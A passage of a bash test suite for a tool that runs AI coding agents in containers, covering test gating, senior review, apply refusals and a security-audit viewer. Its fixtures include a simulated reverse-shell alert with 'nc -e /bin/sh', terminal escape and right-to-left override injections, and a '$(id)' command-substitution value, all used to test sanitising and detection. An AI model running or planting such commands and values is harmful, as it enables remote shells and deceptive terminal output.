  check '[[ $rc == "${c##*|}" && $(tail -n1 <<< "$out") == "cobi: the test command ended, exit $rc" ]]' "test: the container's script reports the end of: ${c%|*}"
done
check '[[ $(bash -c "$(script "kill -9 \$PPID")" 2>/dev/null) != *"command ended"* ]]' "test: ... and says nothing when it is killed itself"
out=$(FAKE_TEST=noisy tcobi test x1 2>&1 || true)
check '[[ $out != *$'"'"'\e'"'"'* && $out != *$'"'"'\xe2\x80\xae'"'"'* && $out != *$'"'"'\a'"'"'* && $out != *$'"'"'\n100\n'"'"'* && $out == *$'"'"'\n300\n'"'"'* ]]' "test: the shown log has no control characters and only its end"
check '[[ $(grep -c "^x\{200\}\$" <<< "$out") == 1 && -z $(grep "^x\{201,\}" <<< "$out") && $(sed -n "/^the end of the output/,\$p" <<< "$out" | wc -l) -le 83 ]]' "test: at most 80 lines of 200 characters"
check '[[ $(<"$X/test.log") == *$'"'"'\e]0;pwned'"'"'* ]]' "test: the log on disk is kept as it was"
mkdir "$X/test.lock"; echo $$ > "$X/test.lock/pid"; echo "$xtip" > "$X/test.lock/sha"
refused tcobi test x1
check '[[ $(tcobi ls --json | jq -r ".tasks[] | select(.id == \"x1\") | .test") == running ]]' "ls --json: running while the tests' process lives"
refused cobi rm x1 --force
echo 999999999 > "$X/test.lock/pid"
check '[[ $(tcobi ls --json | jq -r ".tasks[] | select(.id == \"x1\") | .test") != running ]]' "ls --json: a stale lock is not a running test"
tcobi test x1 >/dev/null
check '[[ $(cut -d" " -f1 "$X/test-result") == pass && ! -e $X/test.lock ]]' "test: a lock left by a crash is taken over"
# A clone that cannot be built ends the run; it never passes for a refused .coi (review_clone runs inside `if !`).
out=$(cd "$TP" && TOP=$TP P=tp MAIN=main BRANCH=ai/x1 REF=refs/task/tp/none T=$X D=$XC STATE=$COBI_STATE COBI_NO_COI=1 bash -c \
  'set -euo pipefail; for m in core session review senior; do . "$1/lib/$m.sh"; done
   if ! review_clone "$2/rc" "$3"; then echo "taken for a bad .coi"; fi' _ "$R" "$tmp" "$xtip" 2>&1 || true)
check '[[ $out == *"cannot build the clone"* && $out != *"bad .coi"* ]]' "a failed clone ends the run, not taken for a bad .coi"
mkdir "$X/senior.lock"; echo $$ > "$X/senior.lock/pid"
refused tcobi test x1                                    # never at the same time as a senior review
rm -r "$X/senior.lock"

# Not run: the project has no command (the agent's own test.sh does not count).
cd "$COBI_PROJECTS/proj"
cobi new nc >/dev/null
N=$COBI_STATE/tasks/proj/nc; NC=$N/clone
printf '#!/bin/sh\nexit 0\n' > "$NC/test.sh"; chmod +x "$NC/test.sh"; git -C "$NC" add test.sh; git -C "$NC" commit -qm ts
ntip=$(git -C "$NC" rev-parse HEAD); lines=$(wc -l < "$FAKE_LOG")
out=$(tcobi test nc 2>&1) && rc=0 || rc=$?
check '[[ $rc == 1 && $out == *"no test command"*"cobi test --set"* && $(wc -l < "$FAKE_LOG") == "$lines" && $(cut -d" " -f1,2 "$N/test-result") == "no-command $ntip" ]]' "test: no command from origin/main: says how to set one, runs nothing (not the agent's test.sh)"
check '[[ $(tcobi ls --json | jq -c ".tasks[] | select(.id == \"nc\") | [.test, .test_sha]") == "[\"none\",null]" ]]' "ls --json: no result is none, test_sha null"

# The order: Ship, tests, senior. tester_due is for watch: a Ship nobody tested, once per commit. senior_due waits for
# the tests: green or no command lets the senior go, red does not.
cd "$TP"
tdue() { T=$X D=$XC TEST_AUTO_MAX=6 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; tester_due' _ "$R"; }
sdue() { T=$X D=$XC SENIOR_ROUNDS=2 SENIOR_AUTO_MAX=6 TEST_AUTO_MAX=6 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; senior_due' _ "$R"; }
ship() { printf '{"sha":"%s","ship":%s}' "$1" "${2:-true}" > "$XC/.task/verdict.json"; }
reset() { rm -rf "$X"/{test-result,test-skipped,test-auto,test-rounds,senior,senior-auto,test.lock,senior.lock,senior-unreviewed} "$XC/.task/asked"; }
reset
check '! tdue' "tester due: not without a verdict"
ship "$xtip" false
check '! tdue' "tester due: not without the reviewer's Ship"
ship "$xtip"
check 'tdue' "tester due: the reviewer said Ship on a commit nobody tested"
check '! sdue' "senior due: not before the tests ran"
echo "$xtip 0" > "$X/senior"
check '! tdue' "tester due: not for a Ship the senior already reviewed (finished before the tester, or a manual senior run)"
rm "$X/senior"
mkdir "$X/senior.lock"; echo $$ > "$X/senior.lock/pid"
check '! tdue' "tester due: not while a senior review runs"
echo 999999999 > "$X/senior.lock/pid"
check 'tdue' "tester due: a senior lock left by a crash or a reboot does not block the task"
rm -r "$X/senior.lock";mkdir "$X/test.lock"; echo $$ > "$X/test.lock/pid"
check '! tdue && ! sdue' "tester due and senior due: not while tests run"
echo 999999999 > "$X/test.lock/pid"; rm -r "$X/test.lock"
echo 6 > "$X/test-auto"
check '! tdue && sdue' "TEST_AUTO_MAX runs used: no more tests, and the senior goes as before"
rm "$X/test-auto"
: > "$FAKE_SAID"; lines=$(wc -l < "$FAKE_LOG")
tcobi test x1 --auto >/dev/null
check '[[ $(cut -d" " -f1,2 "$X/test-result") == "pass $xtip" && $(cat "$X/test-auto") == 1 && $(cat "$X/test-runs") -ge 1 && $(wc -l < "$FAKE_LOG") == $((lines + 1)) && ! -s $FAKE_SAID ]]' "test --auto: runs when due, counts the run, tells the agent nothing on a pass"
check '! tdue && sdue' "green: never twice for one commit, and now the senior is due"
tcobi test x1 --auto >/dev/null
check '[[ $(wc -l < "$FAKE_LOG") == $((lines + 1)) ]]' "test --auto: does nothing when it is not due"
check '[[ $(tcobi ls --json | jq -r ".tasks[] | select(.id == \"x1\") | .tester_runs") == $(cat "$X/test-runs") ]]' "ls --json: tester_runs counts the runs"
for res in fail timeout; do
  printf '%s %s 1 1\n' "$res" "$xtip" > "$X/test-result"
  check '! tdue && ! sdue' "red ($res): no senior for that commit, and no second test run for it"
done
printf 'no-command %s 1 0\n' "$xtip" > "$X/test-result"
check '! tdue && sdue' "no command: the senior goes as before"
rm -f "$X/test-skipped"   # (the run above wrote it: a run that dies leaves it, a result overrides it)
printf 'pass %s 1 0\n' "$(git -C "$XC" rev-parse HEAD~1)" > "$X/test-result"
check 'tdue && ! sdue' "a result for another commit does not count"
rm "$X/test-result"; echo "$xtip" > "$X/test-skipped"
check '! tdue && sdue' "a commit the tester cannot test (.coi) does not hold the senior back"
rm "$X/test-skipped"
printf 'fail %s 1 1\n' "$xtip" > "$X/test-result"; echo 6 > "$X/test-auto"
check '! sdue' "red with TEST_AUTO_MAX used: the result for the commit decides, the senior still waits"
rm "$X/test-auto" "$X/test-result"

echo b >> "$XC/a"; git -C "$XC" commit -qam b; xtip2=$(git -C "$XC" rev-parse HEAD); ship "$xtip2"
printf 'pass %s 1 0\n' "$xtip" > "$X/test-result"
check 'tdue && ! sdue' "a new commit, shipped again: tested again, and the senior waits"
ship "$xtip"; rm -f "$X/test-result"
: > "$FAKE_LOG"; echo 2 > "$X/test-auto"; tcobi test x1 --auto >/dev/null
check '[[ ! -s $FAKE_LOG && $(cat "$X/test-skipped") == "$xtip" && ! -e $X/test-result && $(cat "$X/test-auto") == 2 ]]' "test --auto: the agent committed after the Ship: no run, not due again for that verdict"
check '! tdue' "tester due: not for a verdict that was skipped"

# A commit the tester skips, with the senior unable to start: you are told, as when an agent stops.
gnotes() { T=$X D=$XC P=tp SENIOR_ROUNDS=2 SENIOR_AUTO_MAX=6 TEST_AUTO_MAX=6 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; . "$1/lib/watch.sh"; N=$2; notify() { echo "$*" > "$N"; }; tester_green x1' _ "$R" "$tmp/notes"; }
echo "$xtip 3" > "$X/senior"; ship "$xtip2"; rm -f "$tmp/notes"
gnotes
check '[[ $(cut -d" " -f1,2 "$tmp/notes") == "tp/x1 ready" ]]' "tester_green: the senior has no rounds left: you are told the work is ready"
echo "$xtip 0" > "$X/senior"; rm -f "$tmp/notes"; ship "$xtip2"; printf 'pass %s 1 0\n' "$xtip2" > "$X/test-result"
gnotes
check '[[ ! -e $tmp/notes ]]' "tester_green: the senior can start: no notification, it will call you"
rm -f "$X/senior" "$X/test-result"

# The agent stops on a reviewer verdict that is no Ship: nothing starts the tests or the senior, so you are told
# (unagreed, and the kind idle_kind gives watch). Only a verdict counts, and only as the last word on it.
unag() { T=$X D=$XC SENIOR_ROUNDS=2 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; unagreed' _ "$R"; }
kind() { T=$X D=$XC SENIOR_ROUNDS=2 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/watch.sh"; idle_kind' _ "$R"; }
reset; rm -f "$XC/.task/verdict.json" "$X/senior-verdict"
check '! unag && [[ $(kind) == idle ]]' "unagreed: no verdict (the agent only asked or answered): idle, as before"
ship "$xtip" false
check 'unag && [[ $(kind) == not_shipped ]]' "unagreed: the last verdict is no Ship: not_shipped"
ship "$xtip"
check '! unag && [[ $(kind) == idle ]]' "unagreed: a Ship is no disagreement"
ship "$xtip" false; touch -d '1 minute' "$XC/.task/asked"
check '! unag && [[ $(kind) == idle ]]' "unagreed: a verdict from before your last message is stale"
rm "$XC/.task/asked"; echo "LGTM $xtip" > "$X/senior-verdict"; touch -d '1 minute' "$X/senior-verdict"
check '! unag && [[ $(kind) == idle ]]' "unagreed: a senior review that ended after the verdict (run by hand) counts instead"
touch -d '2 minutes' "$XC/.task/verdict.json"
check 'unag' "unagreed: a newer verdict than that senior review is no Ship again"
rm "$X/senior-verdict"; echo "$xtip 2" > "$X/senior"
check '! unag && [[ $(kind) == open ]]' "unagreed: after the last senior notes it stays open, as before"
ship "$xtip2"; echo "$xtip 2" > "$X/senior"
check '[[ $(kind) == ready ]]' "idle_kind: ready keeps its meaning"
printf '{"sha":"$(id)","ship":false}' > "$XC/.task/verdict.json"; rm "$X/senior"
check '! unag && [[ $(kind) == idle ]]' "unagreed: a verdict with a broken sha reads as none"
rm -f "$XC/.task/verdict.json"

# The senior is told when the tests passed on exactly its commit.
sp() { T=$X BRANCH=ai/x1 MAIN=main R=$R bash -c '. "$R/lib/core.sh"; . "$R/lib/senior.sh"; senior_prompt "$1"' _ "$1"; }
printf 'pass %s 1 0\n' "$xtip" > "$X/test-result"; printf '%s\n' 'make check && echo "a&b \1"' > "$X/test-command"
out=$(sp "$xtip")
check '[[ $out == *"The host already ran \`make check && echo \"a&b \\1\"\` on this exact commit from a clean checkout and it passed: do NOT run the tests again, judge the code."* && $out != *@TESTS@* && $out != *"Do the tests pass"* && $out == *"branch \`ai/x1\`"* ]]' "senior prompt: the tests passed on this commit, so do not run them (the command comes through as it is)"
out=$(sp "$xtip2")
check '[[ $out == *"Do the tests pass from this clean checkout? Run them if there is an obvious command."* && $out != *"already ran"* ]]' "senior prompt: for another commit it is told to run them"
printf 'fail %s 1 1\n' "$xtip" > "$X/test-result"; out=$(sp "$xtip")
check '[[ $out == *"Run them if there is an obvious command"* ]]' "senior prompt: no word of a result that is not a pass"
printf 'no-command %s 1 0\n' "$xtip" > "$X/test-result"; out=$(sp "$xtip")
check '[[ $out == *"Run them if there is an obvious command"* ]]' "senior prompt: with no test command the senior keeps its instruction to run them"

# Red: the agent gets the failure, twice per request of yours; then you do.
rm -f "$X"/{test-result,test-skipped,test-auto,test-rounds}

# apply looks at the tester's result for the very commit it takes.
git stash -qu 2>/dev/null || true; was=$(git symbolic-ref --short HEAD); git switch -qc taketest origin/main
atip=$(git -C "$XC" rev-parse HEAD)
printf 'red \033[31mline\n' > "$X/test.log"
for res in fail timeout cut; do
  printf '%s %s 1 1\n' "$res" "$atip" > "$X/test-result"
  for mode in '' --here; do
    # shellcheck disable=SC2086  # no mode: no argument
    rc=0; out=$(cobi apply x1 $mode 2>&1) || rc=$?
    check '[[ $rc != 0 && $out == *"red [31mline"* && $out == *"cobi apply x1${mode:+ $mode} --force"* && -z $(git status --porcelain -uno) ]] && ! git rev-parse -q --verify refs/task/tp/x1/pending' "apply $mode: $res on that commit: refused with the end of the log, nothing changed"
  done
done
refused cobi apply x1 --agent --force
refused cobi apply x1 --resolved --force
refused cobi apply --force
applied=$(git rev-parse refs/task/tp/x1/applied)
takes() {   # $1: what apply must say, $2: the case, the rest: arguments of apply
  local want=$1 say=$2; shift 2
  out=$(cobi apply x1 "$@" 2>&1) || { echo "$out"; exit 1; }
  check '[[ $out == *"staged on"* && ( -n $want && $out == *"$want"* || -z $want && $out != *warning:* ) ]] && ! git diff --cached --quiet' "$say"
  git reset -q --hard; git update-ref refs/task/tp/x1/applied "$applied"
}
takes "applied because of --force" "apply --force: takes red work, and says so" --force
for res in pass no-command; do printf '%s %s 1 0\n' "$res" "$atip" > "$X/test-result"; takes '' "apply: $res on that commit: no word about tests"; done
cobi test --set 'make check' >/dev/null
printf 'fail %s 1 1\n' "$(git rev-parse origin/main)" > "$X/test-result"; takes "no test result for ${atip:0:9}" "apply: a red result of another commit only warns"
rm "$X/test-result"; takes "no test result for ${atip:0:9}" "apply: no result only warns"
cobi test --set '' >/dev/null
git switch -q "$was"; git branch -qD taketest; rm -f "$X/test.log"
tipn() { echo "n$RANDOM" >> "$XC/a"; git -C "$XC" commit -qam n; ship "$(git -C "$XC" rev-parse HEAD)"; }
said() { grep -c '^--END--$' "$FAKE_SAID" || true; }
: > "$FAKE_SAID"; tipn
FAKE_TEST=noisy tcobi test x1 --auto >/dev/null
msg=$(<"$FAKE_SAID")
check '[[ $(said) == 1 && $msg == "Tests (from cobi): "*"round 1/2"* && $msg == *"Command: ./test.sh"* && $msg == *"exit code 1"* && $msg == *$'"'"'\n300\n'"'"'* && $msg == *"error of coi or the container"* && $(cat "$X/test-rounds") == 1 ]]' "red: the agent is told (command, result, the end of the output), round 1 of 2"
check '[[ $msg != *$'"'"'\e'"'"'* && $msg != *$'"'"'\xe2\x80\xae'"'"'* && $msg != *$'"'"'\n100\n'"'"'* && -z $(grep "^x\{201,\}" <<< "$msg") && $msg != *"last time cobi sends"* ]]' "red: the message has no control characters, 80 lines of 200 characters at most"
check '! tdue' "tester due: not again for the commit that failed"
was=$(cat "$X/test-auto"); rounds=$(cat "$X/test-rounds"); : > "$FAKE_SAID"; tipn
FAKE_TEST=cut tcobi test x1 --auto >/dev/null
check '[[ $(said) == 0 && $(cat "$X/test-rounds") == "$rounds" ]] && tdue && ! sdue' "test --auto: a run that was cut is not sent as a failure, the tests run again, and the senior waits"
FAKE_TEST=cut tcobi test x1 --auto >/dev/null
check '! tdue && ! sdue && [[ $(said) == 0 && $(cut -d" " -f1,2 "$X/test-result") == "cut $(git -C "$XC" rev-parse HEAD)" && $(tcobi ls --json | jq -r ".tasks[] | select(.id == \"x1\") | .test") == none ]]' "test --auto: cut twice on one commit: not a third time, no failure for the agent, and the senior does not go without tests"
echo "$was" > "$X/test-auto"
: > "$FAKE_SAID"; tipn
FAKE_TEST=timeout COBI_TEST_MAX=0 tcobi test x1 --auto >/dev/null
msg=$(<"$FAKE_SAID")
check '[[ $(said) == 1 && $msg == *"round 2/2"* && $msg == *"timeout, it ran longer than 0 minutes"* && $msg == *"last time cobi sends you test failures"* && $(cat "$X/test-rounds") == 2 ]]' "red: a timeout is sent too, round 2 of 2 says it is the last"
: > "$FAKE_SAID"; tipn
FAKE_TEST=fail tcobi test x1 --auto >/dev/null
check '[[ $(said) == 0 && $(cat "$X/test-rounds") == 2 && $(cut -d" " -f1 "$X/test-result") == fail ]]' "red: after two rounds only you are told (notification), the agent is not"
touch -d '1 minute ago' "$X/test-rounds"; touch -d '30 seconds ago' "$XC/.task/asked"; tipn
FAKE_TEST=fail tcobi test x1 --auto >/dev/null
check '[[ $(said) == 1 && $(cat "$X/test-rounds") == 1 ]]' "red: a new message from you starts the count again"
# The agent moved on while the tests ran: a failure of an old commit is not sent.
: > "$FAKE_SAID"; rm -f "$X/test-rounds"; tipn; old=$(git -C "$XC" rev-parse HEAD)
printf '#!/usr/bin/env bash\necho "$3|$7" >> "$FAKE_LOG"\ngit -C "$XC" commit -q --allow-empty -m moved; printf %%s "{\\"sha\\":\\"$(git -C "$XC" rev-parse HEAD)\\",\\"ship\\":true}" > "$XC/.task/verdict.json"; echo "cobi: the test command ended, exit 1"; exit 1\n' > "$tmp/tbin/coi.moving"
cp "$tmp/tbin/coi" "$tmp/tbin/coi.real"; cp "$tmp/tbin/coi.moving" "$tmp/tbin/coi"; chmod +x "$tmp/tbin/coi"
XC=$XC tcobi test x1 --auto >/dev/null
cp "$tmp/tbin/coi.real" "$tmp/tbin/coi"
check '[[ $(said) == 0 && ! -e $X/test-rounds && $(cut -d" " -f1,2 "$X/test-result") == "fail $old" ]]' "red: the agent committed and was reviewed while the tests ran: the old failure is not sent to it"
tipn
echo 6 > "$X/test-auto"; tipn
check '! tdue' "tester due: the total cap holds whatever the agent writes into .task/asked"

# The agent is not running: the failure is not lost, nothing is counted.
printf '#!/bin/sh\ncase "$*" in *pgrep*) exit 1 ;; esac\nexit 0\n' > "$tmp/tbin/incus"
rm -f "$X"/{test-auto,test-rounds}; rm -f "$XC/.task/asked"; tipn
FAKE_TEST=fail tcobi test x1 --auto >/dev/null
check '[[ ! -e $X/test-rounds && $(cut -d" " -f1 "$X/test-result") == fail ]]' "red: an agent that is not running gets nothing, the round is not used up"
printf '#!/bin/sh\ncase "$*" in *load-buffer*) { cat; echo; echo "--END--"; } >> "$FAKE_SAID" ;; esac\nexit 0\n' > "$tmp/tbin/incus"

# The same through cobi watch (one round at a time): a Ship starts the tests, the senior only follows a green.
cobi new w1 >/dev/null
W=$COBI_STATE/tasks/tp/w1; WC=$W/clone
echo w > "$WC/w"; git -C "$WC" add w; git -C "$WC" commit -qm w; wtip=$(git -C "$WC" rev-parse HEAD)
mkdir -p "$tmp/wbin"; cp "$tmp/tbin/coi" "$tmp/tbin/incus" "$tmp/wbin/"
wbox=coi-$(printf %s "$WC" | sha256sum | cut -c1-8)-1
printf '#!/bin/sh\ncase "$*" in "list -f json") echo %s ;; *load-buffer*) { cat; echo; echo --END--; } >> "$FAKE_SAID" ;; esac\nexit 0\n' "'[{\"name\":\"$wbox\",\"status\":\"Running\",\"last_used_at\":\"$(date -u -d '1 hour ago' +%FT%T).5Z\"}]'" > "$tmp/wbin/incus"
chmod +x "$tmp/wbin/incus"
printf '{"state":"idle","ts":%s}' "$(date +%s)" > "$WC/.task/status.json"
w_watch() { PATH=$tmp/wbin:$PATH timeout 3 "$R/bin/cobi" watch >/dev/null 2>&1 </dev/null || true; }
printf '{"sha":"%s","ship":true}' "$wtip" > "$WC/.task/verdict.json"; : > "$FAKE_LOG"
w_watch; sleep 1
check '[[ $(wc -l < "$FAKE_LOG") == 1 && $(cut -d" " -f1,2 "$W/test-result") == "pass $wtip" && ! -e $W/senior.jsonl ]]' "watch: a Ship of an idle agent starts the tests, not the senior"
w_watch; sleep 1
check '[[ $(wc -l < "$FAKE_LOG") == 1 && -e $W/senior.jsonl ]]' "watch: after green the senior starts for that commit, the tests are not run again"
rm -f "$W/senior.jsonl"; echo w2 >> "$WC/w"; git -C "$WC" commit -qam w2; wtip2=$(git -C "$WC" rev-parse HEAD)
printf '{"sha":"%s","ship":true}' "$wtip2" > "$WC/.task/verdict.json"; : > "$FAKE_SAID"
FAKE_TEST=fail w_watch; sleep 1
check '[[ $(cut -d" " -f1,2 "$W/test-result") == "fail $wtip2" && $(grep -c "^--END--" "$FAKE_SAID") == 1 && $(<"$FAKE_SAID") == "Tests (from cobi): "* ]]' "watch: red goes to the agent"
w_watch; sleep 1
check '[[ ! -e $W/senior.jsonl && $(wc -l < "$FAKE_LOG") == 2 ]]' "watch: no senior for a commit whose tests failed, and no second run for it"
printf '{"state":"working","ts":%s}' "$(date +%s)" > "$WC/.task/status.json"; rm "$W/test-result" "$W/test-skipped" 2>/dev/null || true
w_watch; sleep 1
check '[[ $(wc -l < "$FAKE_LOG") == 2 ]]' "watch: never while the agent works"
# A branch that breaks the clone is not retried for ever: the run is counted before it.
cobi new x3 >/dev/null
X3=$COBI_STATE/tasks/tp/x3; git -C "$X3/clone" checkout -q --orphan o; git -C "$X3/clone" commit -qm orphan; git -C "$X3/clone" branch -qM ai/x3
o=$(git -C "$X3/clone" rev-parse HEAD); printf '{"sha":"%s","ship":true}' "$o" > "$X3/clone/.task/verdict.json"
tcobi test x3 --auto >/dev/null 2>&1 || true; tcobi test x3 --auto >/dev/null 2>&1 || true   # a second watch round
check '[[ $(cat "$X3/test-auto") == 1 && ! -e $X3/test.lock && $(cat "$X3/test-skipped") == "$o" && ! -e $X3/test-result ]]' "test --auto: a branch with no common base with main is run once, not on every watch round"
git -C "$X3/clone" update-ref -d refs/heads/ai/x3; echo 0 > "$X3/test-auto"; rm "$X3/test-skipped"
tcobi test x3 --auto >/dev/null 2>&1 || true; tcobi test x3 --auto >/dev/null 2>&1 || true
check '[[ $(cat "$X3/test-auto") == 1 && ! -e $X3/test.lock ]]' "test --auto: a branch the fetch fails on is run once, too"
check 'sdue_x3() { T=$X3 D=$X3/clone TEST_AUTO_MAX=6 bash -c ". \"\$1/lib/core.sh\"; . \"\$1/lib/senior.sh\"; . \"\$1/lib/tester.sh\"; tester_passed \"\$2\"" _ "$R" "$o"; }; sdue_x3' "a run that died leaves no result: the commit counts as one the tester cannot test"
# The senior is capped the same way on such a branch (it used to be counted only after the merge-base).
git -C "$X3/clone" branch -q ai/x3 "$o" 2>/dev/null || git -C "$X3/clone" update-ref refs/heads/ai/x3 "$o"
rm -f "$X3/senior-auto"; git -C "$X3/clone" checkout -q --orphan o2 2>/dev/null; git -C "$X3/clone" branch -qM ai/x3
for i in 1 2 3 4 5 6 7 8; do tcobi senior x3 --auto >/dev/null 2>&1 || true; done
check '[[ $(cat "$X3/senior-auto") == 1 && $(cat "$X3/senior-unreviewed") == "$o" ]]' "senior --auto: a branch that breaks the clone is run once, not on every watch round"
# --detached (cobi-tui, which may be gone): the same branch, run by hand, ends the same way, and you are told.
mkdir -p "$tmp/notebin"; printf '#!/bin/sh\necho "$@" >> "%s"\n' "$tmp/notebin.log" > "$tmp/notebin/notify-send"; chmod +x "$tmp/notebin/notify-send"
rm -f "$tmp/notebin.log" "$X3/senior-auto"
COBI_NO_COI= PATH=$tmp/notebin:$tmp/tbin:$PATH refused cobi senior x3 --detached
sleep 0.5   # notify-send runs in the background
check '[[ $(cat "$tmp/notebin.log") == *"the senior review could not start"* && ! -e $X3/senior-auto && ! -e $X3/senior.lock ]]' "senior --detached: a run that dies before the review sends senior_dead, and does not count as automatic"
rm -f "$tmp/notebin.log"; rm -f "$X3/senior-auto"; COBI_NO_COI= PATH=$tmp/notebin:$tmp/tbin:$PATH refused cobi senior x3
sleep 0.5
check '[[ ! -e $tmp/notebin.log ]]' "senior by hand: no notification for a failure you see yourself"
# An automatic run that ends with no result tells you; the run's own lock does not count as a running test.
tnote() { T=$X3 P=tp TEST_AUTO=$1 TEST_DONE=$2 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/tester.sh"; . "$1/lib/watch.sh"; N=$2; notify() { echo "$*" >> "$N"; }; tester_exit' _ "$R" "$tmp/notes2"; }
rm -f "$tmp/notes2"; tnote 1 ''
check '[[ $(cut -d" " -f1,2 "$tmp/notes2") == "tp/x3 test_error" ]]' "tester_exit: an automatic run without a result sends test_error"
rm -f "$tmp/notes2"; tnote 1 1; tnote '' ''
check '[[ ! -e $tmp/notes2 ]]' "tester_exit: nothing when it had a result, or when you ran it by hand"
snote() { T=$X3 P=tp SENIOR_UNWATCHED=$1 SENIOR_DONE=$2 bash -c '. "$1/lib/core.sh"; . "$1/lib/senior.sh"; . "$1/lib/watch.sh"; N=$2; notify() { echo "$*" >> "$N"; }; senior_exit' _ "$R" "$tmp/notes2"; }
snote 1 ''
check '[[ $(cut -d" " -f1,2 "$tmp/notes2") == "tp/x3 senior_dead" ]]' "senior_exit: an automatic run that died before it could review sends senior_dead"
rm -f "$tmp/notes2"; snote 1 1; snote '' ''
check '[[ ! -e $tmp/notes2 ]]' "senior_exit: nothing once the review ran, or for a manual run"
mkdir -p "$X3/test.lock"; echo "$$" > "$X3/test.lock/pid"
check '! T=$X3 bash -c ". \"$R/lib/core.sh\"; . \"$R/lib/tester.sh\"; echo \$\$ > \"\$T/test.lock/pid\"; tester_running"' "tester_running: the process that holds the lock is not another test"
echo "$$" > "$X3/test.lock/pid"
check 'T=$X3 bash -c ". \"$R/lib/core.sh\"; . \"$R/lib/tester.sh\"; tester_running"' "tester_running: another live process holding the lock is"
rm -r "$X3/test.lock"
cobi rm x3 --force >/dev/null; cobi rm w1 --force >/dev/null

# .coi: coi would read the agent's as config of the clone.
cobi new x2 >/dev/null
X2=$COBI_STATE/tasks/tp/x2; mkdir "$X2/clone/.coi"; echo 'x = 1' > "$X2/clone/.coi/config.toml"; git -C "$X2/clone" add .coi; git -C "$X2/clone" commit -qm coi
: > "$FAKE_LOG"
out=$(tcobi test x2 2>&1) && rc=0 || rc=$?
check '[[ $rc != 0 && $out == *"no tests: .coi in ai/x2"* && ! -s $FAKE_LOG && ! -e $X2/test-clone && $(cat "$X2/test-skipped") == $(git -C "$X2/clone" rev-parse HEAD) && $(cat "$X2/senior-unreviewed") == $(cat "$X2/test-skipped") ]]' "test: refuses a committed .coi, like the senior review, and the senior does not alarm a second time"

# The review gate: the tester's message is not a new request of yours.
RG2=$tmp/rg2; git init -q "$RG2"; mkdir "$RG2/.task"
sed "s#cd /workspace#cd $RG2#" "$R/box/review-gate" > "$tmp/review-gate2"
prompt() { : > "$RG2/.task/gated"; rm -f "$RG2/.task/asked"; jq -nc --arg p "$1" '{prompt: $p}' | sh "$tmp/review-gate2" reset; }
prompt 'Tests (from cobi): the project'"'"'s tests did not pass'
check '[[ ! -e $RG2/.task/gated && ! -e $RG2/.task/asked ]]' "review-gate: a message from the tester re-arms the gate without starting a new count"
prompt 'fix the tests please'
check '[[ ! -e $RG2/.task/gated && -e $RG2/.task/asked ]]' "review-gate: your message does start a new count"

# rm leaves no clone of the tester behind, and waits for a run.
mkdir -p "$X/test-clone/sub"; echo x > "$X/test-clone/sub/f"
cobi rm x1 --force >/dev/null
check '[[ ! -e $X && -z $(git for-each-ref refs/task/tp/x1) ]]' "rm deletes the tester's clone too"
cobi rm x2 --force >/dev/null
cd "$COBI_PROJECTS/proj"; cobi rm nc --force >/dev/null

cobi apply t1 >/dev/null; git commit -qm mine7

name=coi-$(printf %s "$C" | sha256sum | cut -c1-8)-1
mkdir -p "$tmp/home/.coi/audit"
echo '{"timestamp":"2026-01-01T10:00:00.1Z","level":"warning","title":"Root session opened"}' > "$tmp/home/.coi/audit/$name.jsonl"
out=$(HOME=$tmp/home TZ=UTC-2 timeout 2 "$R/bin/cobi" audit 2>&1 || true)
check '[[ $out == *"12:00:00  proj/t1  warning  Root session opened"* ]]' "audit labels events with the task, in local time"
ps='{"pid":5,"ppid":1,"user":"9","name":"claude","command":"claude --model x"}'
snap() { printf '{"timestamp":"2026-01-01T10:00:%s.1Z","processes":{"processes":[%s,{"pid":1,"ppid":0,"user":"0","name":"init","command":"/sbin/init"},{"pid":6,"ppid":5,"user":"9","name":"uv","command":"%s"}]}}\n' "$1" "$ps" "$2"; }
alert() { printf '{"timestamp":"2026-01-01T10:00:%s.2Z","level":"high","title":"Large container I/O write detected","description":"Write %s MB"}\n' "$1" "$2"; }
{ snap 10 "uv sync"; alert 10 400; snap 12 "uv sync"; alert 12 450; snap 14 "npm ci"; alert 14 900; } > "$tmp/home/.coi/audit/$name.jsonl"
out=$(HOME=$tmp/home TZ=UTC timeout 2 "$R/bin/cobi" audit 2>&1 || true)
check '[[ $out == *"Write 400 MB"*"running: uv sync"*"Write 900 MB"*"running: npm ci"* && $out != *"Write 450"* && $out != *init* ]]' "audit names the suspects, folds a repeat, shows new suspects at once"
esc=$'\e'
{ snap 10 'bash -c x\u001b[31m\ny\u202e'; alert 10 "$(printf 'bash -c x\\u001b]0;pwned\\u0007\\u202e\\n%04000d' 0)"; } > "$tmp/home/.coi/audit/$name.jsonl"
out=$(HOME=$tmp/home TZ=UTC timeout 2 "$R/bin/cobi" audit 2>&1 | tail -n +2 || true)   # without the colored header
long=$(grep '.\{300\}' <<< "$out" || true)
check '[[ $out != *"$esc"* && $out == *"bash -c x"* && -z $long ]]' "audit prints event text as one short line, without control characters"
rlo=$'\xe2\x80\xae'   # U+202E, right-to-left override
check '[[ $out != *"$rlo"* ]]' "audit prints nothing that changes the text direction"
{ snap 30 "uv sync"
  printf '{"timestamp":"2026-01-01T10:00:31.1Z","level":"high","title":"Sigma rule matched","evidence":{"process":{"pid":8,"command":"gone"}}}\n'
  snap 32 "uv sync"; } > "$tmp/home/.coi/audit/$name.jsonl"
out=$(HOME=$tmp/home TZ=UTC timeout 2 "$R/bin/cobi" audit 2>&1 || true)
check '[[ $out == *"↳ process (ended): gone"* ]]' "audit says a process ended when the next snapshot does not have it"
# coi kills the container because of an alert: no snapshot with its process ever comes.
lost() {
  snap 40 "uv sync"
  printf '{"timestamp":"2026-01-01T10:00:41.1Z","level":"critical","title":"Reverse shell detected","evidence":{"process":{"pid":99,"command":"nc -e /bin/sh"}}}\n'
}
lost > "$tmp/home/.coi/audit/$name.jsonl"
out=$(HOME=$tmp/home TZ=UTC COBI_AUDIT_WAIT=1 timeout 3 "$R/bin/cobi" audit 2>&1 || true)
check '[[ $out == *"Reverse shell detected"*"↳ process (no snapshot of it): nc -e /bin/sh"* ]]' "audit prints an alert whose process snapshot never comes"
# The alert names its process before the snapshot that shows it; Claude Code's wrapper around the command is dropped.
{ snap 30 "uv sync"
